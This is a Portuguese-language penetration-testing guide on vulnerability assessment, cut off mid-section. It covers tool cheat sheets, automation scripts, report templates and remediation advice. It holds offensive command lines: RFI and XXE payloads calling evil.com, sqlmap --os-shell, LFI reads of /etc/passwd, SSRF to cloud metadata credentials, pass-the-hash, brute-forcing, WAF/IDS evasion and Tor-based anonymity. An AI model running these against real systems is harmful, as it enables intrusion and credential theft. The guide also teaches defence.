# Fase 3 - Avaliação de Vulnerabilidades

## O que é
A avaliação de vulnerabilidades é a fase de **identificação e análise de falhas** de segurança nos ativos descobertos e enumerados. É onde se determina quais vulnerabilidades podem ser exploradas.

---

## Objetivos Principais
- Identificar **vulnerabilidades conhecidas** (CVEs)
- Detectar **configurações incorretas**
- Encontrar **falhas de programação**
- Classificar vulnerabilidades por **severidade**
- Priorizar **vulnerabilidades para exploração**
- Gerar **relatórios detalhados**

---

## Diferença entre Enumeração e Avaliação de Vulnerabilidades

| Aspecto | Enumeração | Avaliação de Vulnerabilidades |
|---------|------------|------------------------------|
| **Foco** | O que existe | O que está vulnerável |
| **Dados** | Portas, serviços | CVEs, falhas |
| **Objetivo** | Mapear | Analisar |
| **Resultado** | Lista de ativos | Lista de vulnerabilidades |
| **Risco** | Médio | Alto |

---

## O que fazer (Checklist)

### Vulnerabilidades Conhecidas
- CVEs identificados
- Versões de software vulneráveis
- Bibliotecas desatualizadas
- Patches não aplicados

### Configurações Incorretas
- Senhas padrão
- Permissões incorretas
- Serviços desnecessários expostos
- Headers de segurança ausentes

### Falhas de Programação
- SQL Injection
- Cross-Site Scripting (XSS)
- Command Injection
- File Inclusion
- Authentication Bypass

### Vulnerabilidades de Infraestrutura
- SSL/TLS fraco
- Protocolos inseguros
- Configurações de rede
- Firewalls mal configurados

---

## Ferramentas Populares Detalhadas

| Ferramenta | Tipo | Descrição | Uso Principal |
|------------|------|-----------|---------------|
| **Nessus** | GUI/CLI | Scanner de vulnerabilidades profissional | Vulnerability scanning |
| **OpenVAS** | GUI/CLI | Scanner de vulnerabilidades open source | Vulnerability scanning |
| **Nikto** | CLI | Scanner de vulnerabilidades web | Web vulnerability scanning |
| **Nmap** | CLI | Scanner de portas com scripts de vulnerabilidade | Vulnerability detection |
| **SQLMap** | CLI | Scanner de SQL Injection | SQLi detection |
| **XSStrike** | CLI | Scanner de XSS | XSS detection |
| **Hydra** | CLI | Brute force de senhas | Password brute force |
| **Medusa** | CLI | Brute force de senhas paralelo | Password brute force |
| **John the Ripper** | CLI | Quebra de senhas | Password cracking |
| **Hashcat** | CLI | Quebra de senhas com GPU | Password cracking |
| **WPScan** | CLI | Scanner de vulnerabilidades WordPress | WordPress scanning |
| **Joomscan** | CLI | Scanner de vulnerabilidades Joomla | Joomla scanning |
| **Droopescan** | CLI | Scanner de CMS | CMS scanning |
| **Wapiti** | CLI | Scanner de vulnerabilidades web | Web vulnerability scanning |
| **ZAP** | GUI/CLI | Scanner de segurança web (OWASP) | Web application testing |
| **Burp Suite** | GUI/CLI | Plataforma de teste de segurança web | Web application testing |

---

## Ferramentas do Kali Linux

### **nessus** - Scanner de Vulnerabilidades
```bash
# Instalar
sudo apt install nessus

# Iniciar
sudo systemctl start nessusd

# Acessar interface web
# https://127.0.0.1:8834
```

### **openvas** - Scanner de Vulnerabilidades
```bash
# Instalar
sudo apt install openvas

# Configurar
sudo gvm-setup

# Iniciar
sudo gvm-start

# Acessar interface web
# https://127.0.0.1:9392
```

### **nikto** - Web Vulnerability Scanner
```bash
# Scan básico
nikto -h target.com

# Scan com portas específicas
nikto -h target.com -p 80,443,8080

# Scan com autenticação
nikto -h target.com -id user:password

# Scan com tuning
nikto -h target.com -Tuning 1234567890abcde

# Output em formato XML
nikto -h target.com -Format xml -o nikto.xml
```

### **nmap** - Vulnerability Scripts
```bash
# Scripts de vulnerabilidade
nmap --script=vuln target.com

# Scripts específicos
nmap --script=http-shellshock target.com
nmap --script=ssl-heartbleed target.com
nmap --script=smb-vuln-ms17-010 target.com
nmap --script=ssl-poodle target.com

# Scan completo com vulnerabilidades
nmap -sV --script=vuln target.com
```

### **sqlmap** - SQL Injection
```bash
# Scan básico
sqlmap -u "http://target.com/page?id=1"

# Scan com autenticação
sqlmap -u "http://target.com/page?id=1" --cookie="session=abc123"

# Scan com POST data
sqlmap -u "http://target.com/login" --data="user=admin&pass=123"

# Dump de banco de dados
sqlmap -u "http://target.com/page?id=1" --dump

# Shell
sqlmap -u "http://target.com/page?id=1" --os-shell
```

### **xssstrike** - XSS Scanner
```bash
# Scan básico
xssstrike -u "http://target.com/page"

# Scan com parâmetros
xssstrike -u "http://target.com/page?q=test"

# Scan com cookies
xssstrike -u "http://target.com/page" --cookie="session=abc123"
```

### **hydra** - Brute Force
```bash
# SSH brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ssh

# FTP brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ftp

# HTTP brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-get /

# HTTP POST brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

### **medusa** - Parallel Brute Force
```bash
# SSH brute force
medusa -h target.com -u admin -P /usr/share/wordlists/rockyou.txt -M ssh

# FTP brute force
medusa -h target.com -u admin -P /usr/share/wordlists/rockyou.txt -M ftp

# HTTP brute force
medusa -h target.com -u admin -P /usr/share/wordlists/rockyou.txt -M http -m DIR:/login
```

### **john the ripper** - Password Cracking
```bash
# Quebrar hash
john hash.txt

# Com wordlist
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

# Quebrar hash Linux
john /etc/shadow

# Listar hashes
john --show hash.txt
```

### **hashcat** - GPU Password Cracking
```bash
# Quebrar hash MD5
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt

# Quebrar hash SHA256
hashcat -m 1400 hash.txt /usr/share/wordlists/rockyou.txt

# Quebrar hash Windows
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt

# Modo brute force
hashcat -m 0 hash.txt -a 3 ?a?a?a?a?a?a
```

### **wpscan** - WordPress Scanner
```bash
# Scan básico
wpscan --url http://target.com

# Scan com API token
wpscan --url http://target.com --api-token YOUR_TOKEN

# Scan de plugins
wpscan --url http://target.com --enumerate vp

# Scan de temas
wpscan --url http://target.com --enumerate vt

# Scan de usuários
wpscan --url http://target.com --enumerate u
```

### **joomscan** - Joomla Scanner
```bash
# Scan básico
joomscan -u http://target.com

# Scan com autenticação
joomscan -u http://target.com -pc admin:password
```

### **droopescan** - CMS Scanner
```bash
# Scan de Drupal
droopescan scan drupal -u http://target.com

# Scan de Joomla
droopescan scan joomla -u http://target.com

# Scan de SilverStripe
droopescan scan silverstripe -u http://target.com
```

### **wapiti** - Web Vulnerability Scanner
```bash
# Scan básico
wapiti -u http://target.com

# Scan com autenticação
wapiti -u http://target.com --auth=admin:password

# Scan de XSS
wapiti -u http://target.com -m xss

# Scan de SQL Injection
wapiti -u http://target.com -m sql
```

### **owasp zap** - Web Application Security
```bash
# Scan básico
zap-baseline.py -t http://target.com

# Scan completo
zap-full-scan.py -t http://target.com

# API scan
zap-api-scan.py -t http://target.com/api swagger.json
```

---

## Técnicas Avançadas de Avaliação

### Vulnerabilidade de SSL/TLS
```bash
# Testar SSL/TLS
sslscan target.com
testssl.sh target.com

# nmap scripts
nmap --script=ssl-enum-ciphers target.com
nmap --script=ssl-heartbleed target.com
nmap --script=ssl-poodle target.com
```

### Vulnerabilidade de Configuração
```bash
# Headers de segurança
nikto -h target.com -Tuning 6

# Configurações incorretas
nmap --script=http-security-headers target.com

# Senhas padrão
hydra -l admin -P /usr/share/seclists/Passwords/Common-Credentials/best1050.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

### Vulnerabilidade de Autenticação
```bash
# Brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ssh

# Credential stuffing
hydra -L users.txt -P passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"

# Password spraying
crackmapexec ssh target.com -u users.txt -p Password1
```

### Vulnerabilidade de Autorização
```bash
# IDOR
curl -X GET http://target.com/api/users/1
curl -X GET http://target.com/api/users/2

# Path traversal
curl "http://target.com/page?file=../../../etc/passwd"

# Local File Inclusion
curl "http://target.com/page?file=../../../../etc/passwd"
```

---

## Classificação de Vulnerabilidades

### CVSS (Common Vulnerability Scoring System)
| Severidade | Score | Descrição |
|------------|-------|-----------|
| **Crítica** | 9.0-10.0 | Exploração remota, sem autenticação |
| **Alta** | 7.0-8.9 | Requer poucas condições |
| **Média** | 4.0-6.9 | Requer condições específicas |
| **Baixa** | 0.1-3.9 | Difícil de explorar |
| **Informativa** | 0.0 | Sem impacto |

### OWASP Top 10 (2021)
1. **A01:2021** - Broken Access Control
2. **A02:2021** - Cryptographic Failures
3. **A03:2021** - Injection
4. **A04:2021** - Insecure Design
5. **A05:2021** - Security Misconfiguration
6. **A06:2021** - Vulnerable and Outdated Components
7. **A07:2021** - Identification and Authentication Failures
8. **A08:2021** - Software and Data Integrity Failures
9. **A09:2021** - Security Logging and Monitoring Failures
10. **A10:2021** - Server-Side Request Forgery (SSRF)

### CWE (Common Weakness Enumeration)
| CWE | Descrição |
|-----|-----------|
| CWE-79 | Cross-site Scripting (XSS) |
| CWE-89 | SQL Injection |
| CWE-22 | Path Traversal |
| CWE-287 | Improper Authentication |
| CWE-798 | Use of Hard-coded Credentials |

---

## Wordlists para Avaliação de Vulnerabilidades

### Senhas Comuns
```bash
/usr/share/wordlists/rockyou.txt
/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt
/usr/share/seclists/Passwords/Common-Credentials/best1050.txt
/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
```

### Usuários Comuns
```bash
/usr/share/seclists/Usernames/top-usernames-shortlist.txt
/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
/usr/share/seclists/Usernames/Names/names.txt
```

### Payloads
```bash
/usr/share/seclists/Fuzzing/special-chars.txt
/usr/share/seclists/Fuzzing/alphanumeric.txt
/usr/share/seclists/Fuzzing/digits/0-99999.txt
```

---

## Scripts de Automação

### Script de Avaliação Completa
```bash
#!/bin/bash
# vuln_assess.sh - Avaliação de vulnerabilidades automatizada

TARGET=$1
OUTPUT="vuln_$(date +%Y%m%d_%H%M%S)"

mkdir -p $OUTPUT

echo "[*] Iniciando avaliação de vulnerabilidades para: $TARGET"

# 1. Nmap Vulnerability Scan
echo "[+] Executando Nmap vulnerability scan..."
nmap -sV --script=vuln $TARGET -oA $OUTPUT/nmap_vuln 2>&1

# 2. Nikto Web Scan
echo "[+] Executando Nikto web scan..."
nikto -h $TARGET -o $OUTPUT/nikto.txt 2>&1

# 3. SSL/TLS Assessment
echo "[+] Avaliando SSL/TLS..."
sslscan $TARGET > $OUTPUT/sslscan.txt 2>&1
testssl.sh $TARGET > $OUTPUT/testssl.txt 2>&1

# 4. WordPress Scan (se aplicável)
echo "[+] Verificando WordPress..."
wpscan --url http://$TARGET --enumerate vp,vt,u -o $OUTPUT/wpscan.txt 2>&1

# 5. Joomla Scan (se aplicável)
echo "[+] Verificando Joomla..."
joomscan -u http://$TARGET -o $OUTPUT/joomscan.txt 2>&1

# 6. SMB Vulnerabilities
echo "[+] Verificando vulnerabilidades SMB..."
nmap --script=smb-vuln-* $TARGET -oA $OUTPUT/nmap_smb_vuln 2>&1

# 7. HTTP Security Headers
echo "[+] Verificando headers de segurança HTTP..."
nmap --script=http-security-headers $TARGET -oA $OUTPUT/nmap_http_headers 2>&1

# 8. Brute Force (opcional - com autorização)
echo "[+] Testando credenciais padrão..."
hydra -l admin -P /usr/share/seclists/Passwords/Common-Credentials/best1050.txt $TARGET http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect" -o $OUTPUT/hydra_admin.txt 2>&1

echo "[*] Avaliação completa! Resultados em: $OUTPUT/"
```

### Script de SQL Injection Testing
```bash
#!/bin/bash
# sqli_test.sh - Teste de SQL Injection

TARGET=$1
URL=$2

echo "[*] Testando SQL Injection em: $TARGET"

# Testar parâmetros
echo "[+] Testando parâmetros..."
sqlmap -u "http://$TARGET/$URL" --batch --risk=3 --level=5 --output-dir=sqli_results/

echo "[*] Teste completo!"
```

### Script de XSS Testing
```bash
#!/bin/bash
# xss_test.sh - Teste de XSS

TARGET=$1
URL=$2

echo "[*] Testando XSS em: $TARGET"

# Testar com XSStrike
echo "[+] Testando com XSStrike..."
xssstrike -u "http://$TARGET/$URL"

# Testar payloads manuais
echo "[+] Testando payloads manuais..."
curl "http://$TARGET/$URL?q=<script>alert(1)</script>"
curl "http://$TARGET/$URL?q=<img src=x onerror=alert(1)>"

echo "[*] Teste completo!"
```

---

## Template de Relatório - Avaliação de Vulnerabilidades

### Estrutura do Relatório
```markdown
# Relatório de Avaliação de Vulnerabilidades

## 1. Resumo Executivo
- Data: [DATA]
- Alvo: [ALVO]
- Total de vulnerabilidades: [NÚMERO]
- Vulnerabilidades críticas: [NÚMERO]

## 2. Classificação de Vulnerabilidades
| Severidade | Quantidade |
|------------|------------|
| Crítica | [NÚMERO] |
| Alta | [NÚMERO] |
| Média | [NÚMERO] |
| Baixa | [NÚMERO] |

## 3. Vulnerabilidades Críticas
### 3.1 [Nome da Vulnerabilidade]
- **CVE**: CVE-XXXX-XXXXX
- **Severidade**: Crítica (10.0)
- **CVSS**: 10.0
- **Descrição**: [DESCRIÇÃO]
- **Impacto**: [IMPACTO]
- **Evidência**: [EVIDÊNCIA]
- **Remediação**: [REMEDIAÇÃO]

## 4. Vulnerabilidades por Categoria
### 4.1 Injection
| Vulnerabilidade | Severidade | Status |
|-----------------|------------|--------|
| SQL Injection | Crítica | Confirmada |
| XSS | Alta | Confirmada |

### 4.2 Authentication
| Vulnerabilidade | Severidade | Status |
|-----------------|------------|--------|
| Brute Force | Alta | Confirmada |
| Weak Password | Média | Confirmada |

## 5. OWASP Top 10 Mapping
| OWASP | Vulnerabilidade | Status |
|-------|-----------------|--------|
| A01:2021 | Broken Access Control | Encontrado |
| A03:2021 | Injection | Encontrado |

## 6. Recomendações
### 6.1 Imediatas (Críticas)
- [RECOMENDAÇÃO]

### 6.2 Curto Prazo (Altas)
- [RECOMENDAÇÃO]

### 6.3 Médio Prazo (Médias)
- [RECOMENDAÇÃO]

## 7. Anexos
- Resultados brutos
- Logs de ferramentas
- Evidências
```

---

## Proxy/VPN/Tor - Anonimato

### VPN (Recomendado)
```bash
# Configurar VPN antes de iniciar avaliação
# Opções: NordVPN, ExpressVPN, Mullvad, ProtonVPN

# Verificar IP externo
curl ifconfig.me
curl icanhazip.com
```

### Tor
```bash
# Instalar Tor
sudo apt install tor

# Iniciar Tor
sudo service tor start

# Usar com Proxychains
proxychains nmap -sV --script=vuln target.com
proxychains sqlmap -u "http://target.com/page?id=1"
```

### Proxychains
```bash
# Configurar /etc/proxychains4.conf
# Adicionar: socks5 127.0.0.1 9050

# Usar com qualquer ferramenta
proxychains hydra -l admin -P wordlist.txt target.com ssh
proxychains wpscan --url http://target.com
```

---

## Rate Limiting e Evasão

### Controle de Taxa
```bash
# nmap com delay entre pacotes
nmap -sV --script=vuln --max-rate 10 target.com

# nikto com delay
nikto -h target.com -Delay 1000

# hydra com timeout
hydra -l admin -P wordlist.txt target.com ssh -W 10

# sqlmap com delay
sqlmap -u "http://target.com/page?id=1" --delay=5
```

### Evasão de WAF/IDS
```bash
# nmap com evasion
nmap -f -D RND:10 --script=vuln target.com
nmap --source-port 53 target.com
nmap -T0 target.com  # Timing paranoid

# sqlmap com evasion
sqlmap -u "http://target.com/page?id=1" --random-agent --tamper=space2comment

# hydra com evasion
hydra -l admin -P wordlist.txt target.com ssh -f -V
```

### Timing Seguro
```bash
# nmap timings (0-5, onde 5 é mais rápido)
nmap -T0 target.com  # Paranoid - muito lento
nmap -T1 target.com  # Sneaky
nmap -T2 target.com  # Polite
nmap -T3 target.com  # Normal (padrão)
nmap -T4 target.com  # Aggressive
nmap -T5 target.com  # Insane - muito rápido
```

---

## Vulnerabilidades Específicas

### Command Injection
```bash
# Testar com curl
curl "http://target.com/page?cmd=ls"
curl "http://target.com/page?cmd=cat%20/etc/passwd"
curl "http://target.com/page?cmd=id"

# Testar com sqlmap
sqlmap -u "http://target.com/page?cmd=ls" --batch

# Payloads comuns
; ls
| ls
`ls`
$(ls)
```

### File Inclusion (LFI/RFI)
```bash
# LFI - Local File Inclusion
curl "http://target.com/page?file=../../../etc/passwd"
curl "http://target.com/page?file=../../../../etc/passwd"
curl "http://target.com/page?file=....//....//....//etc/passwd"

# RFI - Remote File Inclusion
curl "http://target.com/page?file=http://evil.com/shell.txt"
curl "http://target.com/page?file=php://filter/convert.base64-encode/resource=config.php"

# Payloads comuns
../../../etc/passwd
....//....//....//etc/passwd
php://filter/convert.base64-encode/resource=index.php
expect://id
```

### SSRF (Server-Side Request Forgery)
```bash
# Testar SSRF
curl "http://target.com/page?url=http://127.0.0.1"
curl "http://target.com/page?url=http://169.254.169.254/latest/meta-data/"
curl "http://target.com/page?url=file:///etc/passwd"

# Metadados AWS
curl "http://target.com/page?url=http://169.254.169.254/latest/meta-data/"
curl "http://target.com/page?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

### XXE (XML External Entity)
```bash
# Testar XXE
curl -X POST http://target.com/api \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>'

# Payloads comuns
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]>
```

### CSRF (Cross-Site Request Forgery)
```bash
# Verificar tokens CSRF
curl -v http://target.com/form
grep -i "csrf" response.html

# Testar sem token
curl -X POST http://target.com/action \
  -d "param=value"

# Testar com token inválido
curl -X POST http://target.com/action \
  -H "X-CSRF-Token: invalid" \
  -d "param=value"
```

---

## Burp Suite - Uso Detalhado

### Configuração
```bash
# Iniciar Burp Suite
burpsuite

# Configurar proxy no navegador
# Proxy: 127.0.0.1:8080

# Instalar CA certificate
# Acessar http://burp e baixar certificate
```

### Scanner
```bash
# Adicionar alvo
Target -> Add Sitemap

# Scan de vulnerabilidades
Scan -> New Scan -> Task configuration

# Tipos de scan:
# - Active Scan: Testa vulnerabilidades ativamente
# - Passive Scan: Analisa tráfego passivamente
```

### Intruder
```bash
# Brute force com Intruder
1. Enviar request para Intruder
2. Definir positions (§markers§)
3. Seleciónar tipo de ataque:
# - Sniper: Um payload por position
# - Battering Ram: Mesmo payload em todas positions
# - Pitchfork: Payloads paralelos
# - Cluster Bomb: Combinações de payloads
4. Carregar payloads
5. Iniciar ataque
```

### Repeater
```bash
# Testar manualmente requests
1. Enviar request para Repeater
2. Modificar request
3. Enviar e analisar response
4. Testar diferentes payloads
```

### Decoder
```bash
# Decodificar dados
# - URL decode
# - HTML decode
# - Base64 decode
# - Hex decode
# - Gzip decode
```

### Comparer
```bash
# Comparar responses
1. Enviar responses para Comparer
2. Selecionar tipo de comparação
3. Analisar diferenças
```

---

## SSL/TLS Avançado

### Heartbleed
```bash
# Testar Heartbleed
nmap --script=ssl-heartbleed target.com
sslscan target.com

# Script manual
echo -e "GET / HTTP/1.0\r\nHost: target.com\r\n\r\n" | openssl s_client -connect target.com:443
```

### POODLE
```bash
# Testar POODLE
nmap --script=ssl-poodle target.com
testssl.sh --poodle target.com
```

### ROBOT
```bash
# Testar ROBOT
nmap --script=ssl-robot target.com
testssl.sh --robot target.com
```

### BEAST
```bash
# Testar BEAST
testssl.sh --beast target.com
```

### CRIME
```bash
# Testar CRIME
testssl.sh --crime target.com
```

### FREAK
```bash
# Testar FREAK
testssl.sh --freak target.com
```

### Logjam
```bash
# Testar Logjam
testssl.sh --logjam target.com
```

---

## Active Directory Vulnerability Testing

### Enumeração de Vulnerabilidades AD
```bash
# Kerberoasting
impacket-GetUserSPNs example.com/user:password -request

# AS-REP Roasting
impacket-GetNPUsers.py example.com/ -usersfile users.txt -format hashcat

# Pass the Hash
impacket-psexec example.com/user@target.com -hashes aad3b435b51404eeaad3b435b51404ee:da76f...
```

### Ferramentas AD
```bash
# Bloodhound
bloodhound-python -u user -p password -d example.com -c All

# SharpHound
SharpHound.exe -c All

# ADExplorer
ADExplorer.exe -domain example.com -user user -password password
```

### Vulnerabilidades Comuns AD
```bash
# Weak passwords
crackmapexec smb target.com -u users.txt -p passwords.txt

# Unconstrained delegation
# Verificar com Bloodhound

# Kerberos AES
# Verificar com Impacket
```

---

## API Vulnerability Testing

### REST API Testing
```bash
# Testar endpoints
curl -X GET http://target.com/api/users
curl -X POST http://target.com/api/users -d '{"name":"test"}'
curl -X PUT http://target.com/api/users/1 -d '{"name":"updated"}'
curl -X DELETE http://target.com/api/users/1

# Testar autenticação
curl -H "Authorization: Bearer token" http://target.com/api/users
curl -H "X-API-Key: key" http://target.com/api/users
```

### GraphQL API Testing
```bash
# Introspection query
curl -X POST http://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}'

# Testar queries
curl -X POST http://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users { id name email } }"}'
```

### API Security Headers
```bash
# Verificar headers
curl -I http://target.com/api

# Headers importantes:
# - X-Frame-Options
# - X-Content-Type-Options
# - X-XSS-Protection
# - Content-Security-Policy
# - Strict-Transport-Security
```

---

## Template de Relatório Mais Detalhado

### Estrutura do Relatório
```markdown
# Relatório de Avaliação de Vulnerabilidades

## 1. Resumo Executivo
- Data: [DATA]
- Alvo: [ALVO]
- Escopo: [ESCOPO]
- Metodologia: [METODOLOGIA]
- Total de vulnerabilidades: [NÚMERO]
- Vulnerabilidades críticas: [NÚMERO]

## 2. Visão Geral da Segurança
### 2.1 Score de Segurança
- Score Geral: [SCORE]
- Classificação: [CLASSIFICAÇÃO]

### 2.2 Distribuição de Severidade
| Severidade | Quantidade | Percentual |
|------------|------------|------------|
| Crítica | [NÚMERO] | [PERCENTUAL] |
| Alta | [NÚMERO] | [PERCENTUAL] |
| Média | [NÚMERO] | [PERCENTUAL] |
| Baixa | [NÚMERO] | [PERCENTUAL] |

## 3. Vulnerabilidades Críticas
### 3.1 [Nome da Vulnerabilidade]
- **CVE**: CVE-XXXX-XXXXX
- **Severidade**: Crítica (10.0)
- **CVSS**: 10.0
- **CWE**: CWE-XXX
- **Descrição**: [DESCRIÇÃO]
- **Impacto**: [IMPACTO]
- **Evidência**: [EVIDÊNCIA]
- **Remediação**: [REMEDIAÇÃO]
- **Referências**: [REFERÊNCIAS]

## 4. Vulnerabilidades por Categoria
### 4.1 Injection
| Vulnerabilidade | Severidade | Status | CWE |
|-----------------|------------|--------|-----|
| SQL Injection | Crítica | Confirmada | CWE-89 |
| XSS | Alta | Confirmada | CWE-79 |

### 4.2 Authentication
| Vulnerabilidade | Severidade | Status | CWE |
|-----------------|------------|--------|-----|
| Brute Force | Alta | Confirmada | CWE-307 |
| Weak Password | Média | Confirmada | CWE-521 |

### 4.3 Authorization
| Vulnerabilidade | Severidade | Status | CWE |
|-----------------|------------|--------|-----|
| IDOR | Alta | Confirmada | CWE-639 |
| Path Traversal | Crítica | Confirmada | CWE-22 |

### 4.4 Configuration
| Vulnerabilidade | Severidade | Status | CWE |
|-----------------|------------|--------|-----|
| Missing Headers | Média | Confirmada | CWE-693 |
| Default Credentials | Crítica | Confirmada | CWE-798 |

## 5. OWASP Top 10 Mapping
| OWASP | Vulnerabilidade | Status | Quantidade |
|-------|-----------------|--------|------------|
| A01:2021 | Broken Access Control | Encontrado | [NÚMERO] |
| A03:2021 | Injection | Encontrado | [NÚMERO] |

## 6. Metodologia
### 6.1 Ferramentas Utilizadas
| Ferramenta | Versão | Uso |
|------------|--------|-----|
| Nmap | 7.92 | Port scanning |
| Nikto | 2.5.0 | Web scanning |
| SQLMap | 1.6 | SQL injection |

### 6.2 Testes Realizados
- [TESTE 1]
- [TESTE 2]

## 7. Recomendações
### 7.1 Imediatas (Críticas)
- [RECOMENDAÇÃO]
- [IMPACTO ESPERADO]

### 7.2 Curto Prazo (Altas)
- [RECOMENDAÇÃO]
- [IMPACTO ESPERADO]

### 7.3 Médio Prazo (Médias)
- [RECOMENDAÇÃO]
- [IMPACTO ESPERADO]

### 7.4 Longo Prazo (Baixas)
- [RECOMENDAÇÃO]
- [IMPACTO ESPERADO]

## 8. Anexos
- Resultados brutos
- Logs de ferramentas
- Evidências
- Glossário
```

---

## Guias de Remediação

### SQL Injection
```markdown
# Remediação
1. Usar prepared statements
2. Validação de entrada
3. Princípio do menor privilégio
4. WAF (Web Application Firewall)

# Exemplo (PHP - Errado)
$query = "SELECT * FROM users WHERE id = " . $_GET['id'];

# Exemplo (PHP - Correto)
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$_GET['id']]);
```

### XSS
```markdown
# Remediação
1. Validação de entrada
2. Encoding de saída
3. Content Security Policy (CSP)
4. HttpOnly cookies

# Exemplo (PHP - Errado)
echo $_GET['name'];

# Exemplo (PHP - Correto)
echo htmlspecialchars($_GET['name'], ENT_QUOTES, 'UTF-8');
```

### Command Injection
```markdown
# Remediação
1. Não usar shell commands
2. Validação de entrada
3. Whitelist de caracteres
4. Escapar caracteres especiais

# Exemplo (PHP - Errado)
system("ping " . $_GET['host']);

# Exemplo (PHP - Correto)
$host = escapeshellarg($_GET['host']);
system("ping " . $host);
```

### File Inclusion
```markdown
# Remediação
1. Whitelist de arquivos
2. Não usar variáveis em paths
3. Desabilitar allow_url_include
4. Validação de extensão

# Exemplo (PHP - Errado)
include($_GET['page'] . ".php");

# Exemplo (PHP - Correto)
$allowed = ['home', 'about', 'contact'];
$page = in_array($_GET['page'], $allowed) ? $_GET['page'] : 'home';
include($page . ".php");
```

### SSRF
```markdown
# Remediação
1. Whitelist de URLs
2. Validação de DNS
3. Bloquear IPs internos
4. Usar segmentação de rede

# Exemplo (PHP - Correto)
$allowed_hosts = ['api.example.com', 'cdn.example.com'];
$url = parse_url($_GET['url']);
if (in_array($url['host'], $allowed_hosts)) {
    // Fazer requisição
}
```

### Weak Authentication
```markdown
# Remediação
1. MFA (Multi-Factor Authentication)
2. Políticas de senhas fortes
3. Account lockout
4. Rate limiting

# Exemplo
- Mínimo 12 caracteres
- Letras maiúsculas e minúsculas
- Números e caracteres especiais
- Não usar senhas comuns
```

### Security Misconfiguration
```markdown
# Remediação
1. Headers de segurança
2. Desabilitar diretórios listing
3. Remover versões de software
4. Configurar SSL/TLS corretamente

# Headers importantes
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
X-XSS-Protection: 1; mode=block
Content-Security-Policy: default-src 'self'
Strict-Transport-Security: max-age=31536000; includeSubDomains
```

---

## Considerações Legais
- **Autorização**: Sempre ter autorização formal do alvo
- **Escopo**: Respeitar os limites definidos no contrato
- **Logging**: Documentar todas as ações realizadas
- **Responsabilidade**: Não causar danos ao alvo
- **Rate Limiting**: Controlar a taxa de requisições
- **Senhas**: Não armazenar senhas encontradas em texto claro

---

## Melhores Práticas
1. **Documentar tudo** desde o início
2. **Usar wordlists** atualizadas para brute force
3. **Não se apressar** — avaliação completa leva tempo
4. **Validar vulnerabilidades** manualmente
5. **Manter sigilo** sobre as informações coletadas
6. **Atualizar ferramentas** antes de usar
7. **Controlar taxa** de requisições para evitar detecção
8. **Usar proxies** para anonimato quando necessário
9. **Classificar vulnerabilidades** por severidade
10. **Priorizar remediação** baseado no risco

---

## Exemplo de Fluxo Completo

```bash
# 1. Nmap Vulnerability Scan
nmap -sV --script=vuln target.com -oA nmap_vuln

# 2. Nikto Web Scan
nikto -h target.com -o nikto.txt

# 3. SSL/TLS Assessment
sslscan target.com
testssl.sh target.com

# 4. WordPress Scan
wpscan --url http://target.com --enumerate vp,vt,u

# 5. SQL Injection Testing
sqlmap -u "http://target.com/page?id=1" --batch

# 6. XSS Testing
xssstrike -u "http://target.com/page?q=test"

# 7. Brute Force Testing
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ssh

# 8. Report Generation
# Compilar todos os resultados em relatório final
```

---

## 12. Cloud Vulnerability Testing (AWS, Azure, GCP)

### 12.1 AWS Vulnerability Testing

#### 12.1.1 Ferramentas AWS

- **Prowler** - Auditoria de segurança AWS
- **Prowler 4.x** - Versão avançada com relatórios
- **ScoutSuite** - Auditoria multi-nuvem
- **CloudMapper** - Visualização e auditoria
- **Pacu** - Framework de exploração
- **Steampipe** - Query de infraestrutura como código
- **CloudQuery** - Inventário de recursos cloud

#### 12.1.2 Técnicas AWS

```bash
# Auditoria IAM
aws iam get-account-password-policy
aws iam list-attached-user-policies --user-name username

# Verificar S3 público
aws s3api get-bucket-acl --bucket bucket-name
aws s3api get-bucket-policy --bucket bucket-name

# Verificar Security Groups
aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values=0.0.0.0/0

# Verificar instâncias expostas
aws ec2 describe-instances --filters Name=instance-state-name,Values=running

# Verificar RDS público
aws rds describe-db-instances --filters Name=publicly-accessible,Values=true
```

### 12.2 Azure Vulnerability Testing

#### 12.2.1 Ferramentas Azure

- **MICROBURST** - Auditoria Azure
- **AADInternals** - Testes Azure AD
- **ROADtools** - Exploração Azure
- **AzureHound** - Coletor BloodHound

#### 12.2.2 Técnicas Azure

```bash
# Verificar usuários com permissões elevadas
az ad user list --query "[?adminConsentedAppIds]!=null"

# Verificar Storage público
az storage account list --query "[?allowBlobPublicAccess==true]"

# Verificar Key Vault exposto
az keyvault list --query "[!contains(properties.networkAcls.defaultAction,'Deny')]"

# Verificar VMs sem NSG
az vm list --query "[?networkProfile.networkInterfaces[].id==null]"
```

### 12.3 GCP Vulnerability Testing

#### 12.3.1 Ferramentas GCP

- **Prowler** - Auditoria GCP
- **ScoutSuite** - Auditoria multi-nuvem
- **GCPBucketBrute** - Enumeração de buckets
- **CloudSploit** - Scanner de segurança

#### 12.3.2 Técnicas GCP

```bash
# Verificar buckets públicos
gsutil iam get gs://bucket-name
